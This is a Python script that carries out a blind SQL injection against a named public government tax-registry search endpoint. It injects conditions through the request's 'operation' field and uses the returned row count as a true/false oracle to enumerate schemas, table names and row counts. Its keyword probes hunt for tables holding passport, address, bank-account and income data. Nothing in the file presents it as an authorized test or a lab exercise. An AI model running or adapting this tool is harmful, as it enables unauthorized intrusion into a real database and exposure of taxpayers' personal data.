"""Inventory of the PostgreSQL instance behind the grp payerseek endpoint.

The injection point has no column scope of its own, but subqueries work, so the
endpoint is used as a boolean oracle over arbitrary SQL: a condition that holds
returns the 209 rows of the payerseek table, a condition that does not returns
none.

The service allows roughly one request per second, so the inventory is built
with the cheapest statements that answer a question:

  * one request per keyword probe over the table names,
  * one request per row count, aggregated with query_to_xml(),
  * character by character only for the schema list and for a sample of names.

Usage:
  python3 tools/grp/pg_inventory.py --counts
  python3 tools/grp/pg_inventory.py --probes
  python3 tools/grp/pg_inventory.py --schemas
  python3 tools/grp/pg_inventory.py --sample 20
"""
import argparse
import json
import os
import subprocess
import sys
import time

URL = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"
HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "pg_inventory.json")
GAP = 1.7

KEYWORDS = [
    "PAY", "SEEK", "EXCL", "UNP", "TAX", "PASP", "PASPORT", "ADR", "ADDRESS", "ADRES",
    "FL", "REG", "REESTR", "NDS", "PERSON", "DECL", "DECLAR", "SVED", "DOC", "BANK",
    "ACCOUNT", "SCHET", "INCOME", "DOHOD", "SUM", "EMPLOY", "BOOK", "CARD", "LICEN",
    "LICENSE", "UL", "IP", "INDIVID", "FIZ", "YU", "IPN", "KPP", "OGRN", "INN",
    "TEMP", "TEMP_", "TMP", "TEST", "LOG", "AUDIT", "ERROR", "MESSAGE", "REQUEST",
    "SESSION", "USER", "ROLE", "GRANT", "SECURITY", "CONFIG", "SETTINGS", "DICT",
    "CLASSIFIER", "OKVED", "OKVED2", "KPP_", "REGION", "CITY", "STREET", "HOUSE",
]


def post(operation, name="Владимир", unp="100235551"):
    body = json.dumps({"unp": unp, "name": name, "operation": operation}, ensure_ascii=False)
    for _ in range(15):
        p = subprocess.run(
            ["curl", "-sSk", "-m", "90", "-X", "POST", "-H", "Content-Type: application/json",
             "-d", body, URL],
            capture_output=True,
        )
        raw = p.stdout
        if raw.startswith(b"Too many"):
            time.sleep(GAP)
            continue
        try:
            doc = json.loads(raw)
        except Exception:
            return None
        if doc.get("status") is not None:
            return None
        return len(doc.get("payerSeeks") or [])
    return None


def truth(condition):
    """TRUE when the database agrees with the condition."""
    rows = post(f"= 'x' OR ({condition}) OR '1' =")
    if rows is None:
        return None
    return rows > 0


def oracle_int(expression):
    lo, hi = 0, 1
    while truth(f"(SELECT {expression})>={hi}") is True:
        lo, hi = hi, hi * 2
        if hi > 1 << 40:
            break
    while lo + 1 < hi:
        mid = (lo + hi) // 2
        verdict = truth(f"(SELECT {expression})>={mid}")
        if verdict is None:
            return None
        if verdict:
            lo = mid
        else:
            hi = mid
    return lo


def oracle_text(expression, max_len=400, cache_key=None):
    """Read a text expression, one character per request."""
    cache = {}
    if cache_key and os.path.exists(OUT):
        cache = json.load(open(OUT, encoding="utf-8")).get("texts", {})
    if cache_key and cache_key in cache:
        return cache[cache_key]
    length = oracle_int(f"length({expression})")
    if length is None:
        return None
    length = min(length, max_len)
    text = []
    for i in range(1, length + 1):
        code = None
        for low, high in ((1, 128), (128, 0x2000)):
            probe = truth(f"(SELECT ascii(substr({expression},{i},1)))>={high}")
            if probe is None:
                continue
            if not probe:
                lo, hi = low, high
                while lo + 1 < hi:
                    mid = (lo + hi) // 2
                    verdict = truth(f"(SELECT ascii(substr({expression},{i},1)))>{mid}")
                    if verdict is None:
                        break
                    if verdict:
                        lo = mid
                    else:
                        hi = mid
                code = hi
                break
        if code is None:
            break
        text.append(chr(code))
        if (i % 20) == 0:
            print(f"  ... {i}/{length}: {''.join(text)[-60:]!r}", file=sys.stderr, flush=True)
    out = "".join(text)
    if cache_key:
        cache[cache_key] = out
        save({"texts": cache})
    return out


def save(extra=None):
    data = {}
    if os.path.exists(OUT):
        data = json.load(open(OUT, encoding="utf-8"))
    if extra:
        data.update(extra)
    json.dump(data, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    return data


def load():
    return json.load(open(OUT, encoding="utf-8")) if os.path.exists(OUT) else {}


def table_count():
    expr = ("count(*) FROM pg_catalog.pg_tables WHERE schemaname NOT IN "
            "('pg_catalog','information_schema')")
    value = oracle_int(expr)
    save({"table_count": value})
    return value


def schemas():
    expr = ("(SELECT string_agg(DISTINCT schemaname, ',' ORDER BY schemaname) "
            "FROM pg_catalog.pg_tables)")
    value = oracle_text(expr, 200, "schemas")
    save({"schemas": value})
    return value


def probes():
    """Which words occur in table names."""
    found = {}
    for word in KEYWORDS:
        count = oracle_int(
            "count(*) FROM pg_catalog.pg_tables WHERE position("
            f"'{word}' in upper(tablename))>0")
        if count:
            found[word] = count
        print(f"  {word:12} -> {count}", flush=True)
    save({"keyword_probes": found})
    return found


def rows_of_table(name):
    """Row count of one table through query_to_xml()."""
    expr = ("(SELECT sum((xpath('/row/count/text()', query_to_xml("
            f"'SELECT count(*) FROM {name}', false, true, '')))[1]::text::int) FROM "
            "pg_catalog.pg_tables WHERE upper(tablename)="
            f"'{name.upper()}'")
    return oracle_int(expr)


def total_rows():
    """Row count of every table of the database in one statement."""
    expr = ("(SELECT sum((xpath('/row/count/text()', query_to_xml("
            "'SELECT count(*) FROM '||schemaname||'.'||tablename, false, true, '')"
            ")))[1]::text::int) FROM pg_catalog.pg_tables WHERE schemaname NOT IN "
            "('pg_catalog','information_schema')")
    return oracle_int(expr)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--count", action="store_true")
    ap.add_argument("--schemas", action="store_true")
    ap.add_argument("--probes", action="store_true")
    ap.add_argument("--total-rows", action="store_true")
    ap.add_argument("--sample", type=int, default=0,
                    help="read the first N table names character by character")
    args = ap.parse_args()

    if args.count:
        print("tables:", table_count())
    if args.schemas:
        print("schemas:", schemas())
    if args.probes:
        print("probes:", probes())
    if args.total_rows:
        print("total rows:", total_rows())
    if args.sample:
        expr = ("(SELECT string_agg(tablename, ',' ORDER BY tablename) FROM "
                "pg_catalog.pg_tables WHERE schemaname NOT IN "
                "('pg_catalog','information_schema'))")
        names = oracle_text(expr, args.sample * 25, "sample_names")
        save({"sample_names": names})
        print("sample:", names)
    if not any((args.count, args.schemas, args.probes, args.total_rows, args.sample)):
        ap.error("pick an action")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
